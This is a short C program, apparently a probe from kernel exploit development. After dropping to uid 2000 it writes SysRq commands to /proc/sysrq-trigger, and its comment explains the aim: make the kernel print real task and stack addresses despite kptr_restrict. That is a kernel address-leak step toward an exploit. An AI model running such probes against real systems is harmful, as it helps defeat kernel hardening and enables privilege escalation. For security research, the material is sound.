/* Can uid 2000 write /proc/sysrq-trigger?  SysRq 'w' dumps all blocked tasks via
 * sched_show_task, and 'l'/'t' dump stacks.  If writable, we could provoke the
 * "task: %p task.stack: %p" line for OUR task without any fault.
 *
 * (The line uses plain %p so it prints real addresses regardless of
 * kptr_restrict -- confirmed by grepping vmlinux for "%stask: %p task.stack: %p".)
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/prctl.h>
#include <unistd.h>

static void try_sysrq(char c)
{
    char p[64];
    snprintf(p, sizeof p, "/proc/sysrq-trigger");
    int fd = open(p, O_WRONLY);
    if (fd < 0) { printf("[sq] open sysrq-trigger: %s\n", strerror(errno)); return; }
    char b[2] = { c, 0 };
    ssize_t n = write(fd, b, 1);
    printf("[sq] write '%c' -> %zd (%s)\n", c, n, n < 0 ? strerror(errno) : "ok");
    close(fd);
}

int main(void)
{
    setvbuf(stdout, NULL, _IONBF, 0);
    printf("[sq] uid before = %d\n", getuid());
    if (setgid(2000) || setuid(2000)) { printf("[sq] setuid failed\n"); return 1; }
    prctl(PR_SET_DUMPABLE, 1, 0, 0, 0);
    printf("[sq] uid after = %d, dumpable restored\n", getuid());
    try_sysrq('w');
    try_sysrq('l');
    try_sysrq('t');
    printf("[sq] done\n");
    return 0;
}
